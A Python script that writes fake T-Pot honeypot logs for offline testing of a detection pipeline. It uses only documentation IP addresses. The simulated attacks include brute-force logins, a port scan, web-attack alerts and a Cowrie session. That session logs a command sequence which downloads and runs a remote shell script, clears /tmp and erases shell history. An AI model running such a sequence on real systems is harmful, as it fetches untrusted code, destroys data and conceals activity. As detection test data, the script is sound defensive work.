"""
Make fake T-Pot logs (same field names as the real logstash-* documents) so the
pipeline can be tested with no VM:

    python make_sample_logs.py                     # writes sample_logs.jsonl
    python hive_export.py --input sample_logs.jsonl
    python hive_isolation_forest.py
    python hive_score.py --input sample_logs.jsonl --dry-run

All source addresses are reserved TEST-NET documentation addresses (RFC 5737).
The parser accepts these only when ALLOW_TEST_NETS=true is set for the offline demo.
"""

import ipaddress
import json
import random
from datetime import datetime, timedelta, timezone

random.seed(7)
START = datetime.now(timezone.utc).replace(second=0, microsecond=0) - timedelta(hours=24)
COUNTRIES = [("Example region A", 39.9, 116.4), ("Example region B", 37.7, -122.4), ("Example region C", 55.7, 37.6),
             ("Example region D", -23.5, -46.6), ("Example region E", 52.4, 4.9), ("Example region F", 19.1, 72.9)]
docs = []


# RFC 5737 documentation-only ranges. The parser accepts these only when
# ALLOW_TEST_NETS=true is set in .env. No routable source IPs are generated.
_TEST_NETWORKS = [ipaddress.ip_network(n) for n in (
    "192.0.2.0/24", "198.51.100.0/24", "203.0.113.0/24"
)]
_TEST_ADDRESSES = [str(address) for network in _TEST_NETWORKS for address in network.hosts()]

def ip(n):
    return _TEST_ADDRESSES[n % len(_TEST_ADDRESSES)]


def base(t, src, honeypot, port):
    c = random.choice(COUNTRIES)
    return {"@timestamp": t.isoformat().replace("+00:00", "Z"), "type": honeypot, "src_ip": src,
            "dest_port": port,
            "geoip": {"country_name": c[0], "location": {"lat": c[1], "lon": c[2]}}}


def at(minute, sec=0):
    return START + timedelta(minutes=minute, seconds=sec)


# Background noise: hundreds of IPs touching one or two ports a few times
for i in range(1500):
    src, m = ip(i), random.randint(0, 1439)
    for k in range(random.randint(1, 4)):
        port = random.choice([22, 23, 80, 443, 445, 3389, 8080, 5900, 1433])
        hp = random.choice(["Honeytrap", "Dionaea", "Suricata"])
        d = base(at(m, k * 7), src, hp, port)
        if hp == "Suricata":
            d["event_type"] = "flow"
        docs.append(d)

# Normal-ish SSH guessing: a couple of failed logins
for i in range(300):
    src, m = ip(2000 + i), random.randint(0, 1439)
    for k in range(random.randint(1, 3)):
        d = base(at(m, k * 3), src, "Cowrie", 22)
        d.update(eventid="cowrie.login.failed", username="root", password="123456",
                 message="login attempt [root/123456] failed")
        docs.append(d)

# Successful logins are NOT failed logins (the old script counted them as failed)
for i in range(40):
    d = base(at(random.randint(0, 1439)), ip(3000 + i), "Cowrie", 22)
    d.update(eventid="cowrie.login.success", username="root", password="admin",
             message="login attempt [root/admin] succeeded")
    docs.append(d)

# --- the attacks the model should flag ---
users = ["root", "admin", "ubuntu", "oracle", "test", "pi", "postgres", "git", "user", "ftp"]
for k in range(220):                     # heavy SSH brute force
    d = base(at(300, k), "198.51.100.77", "Cowrie", 22)
    u = users[k % len(users)] + str(k % 25)
    d.update(eventid="cowrie.login.failed", username=u, message=f"login attempt [{u}/pass] failed")
    docs.append(d)

for k in range(400):                     # port scan + Suricata scan alerts
    d = base(at(610, k // 2), "203.0.113.9", "Honeytrap", 1000 + k)
    docs.append(d)
    if k % 20 == 0:
        a = base(at(610, k // 2), "203.0.113.9", "Suricata", 1000 + k)
        a.update(event_type="alert", alert={"signature": "ET SCAN Suspicious inbound to mySQL port 3306",
                                            "category": "Attempted Information Leak", "severity": 2})
        docs.append(a)

for k, cmd in enumerate(["uname -a", "cat /proc/cpuinfo", "wget http://example.invalid/x.sh",
                         "chmod +x x.sh", "./x.sh", "crontab -l", "rm -rf /tmp/*", "history -c"] * 4):
    d = base(at(900, k * 4), "192.0.2.200", "Cowrie", 22)   # logged in and ran commands
    d.update(eventid="cowrie.command.input", input=cmd, username="root")
    docs.append(d)

for k in range(60):                      # web attack
    d = base(at(1200, k * 2), "198.51.100.150", "Tanner", 80)
    docs.append(d)
    if k % 6 == 0:
        a = base(at(1200, k * 2), "198.51.100.150", "Suricata", 80)
        a.update(event_type="alert", alert={"signature": "ET WEB_SERVER Possible SQL Injection Attempt",
                                            "category": "Web Application Attack", "severity": 1})
        docs.append(a)

# Must be excluded: loopback and private ranges.
for src in ["10.0.0.5", "192.168.1.20", "127.0.0.1"]:
    for k in range(50):
        docs.append(base(at(100, k), src, "Suricata", 64297) | {"event_type": "flow"})

random.shuffle(docs)
with open("sample_logs.jsonl", "w") as f:
    for d in docs:
        f.write(json.dumps(d) + "\n")
print(f"Wrote {len(docs):,} fake T-Pot documents -> sample_logs.jsonl")
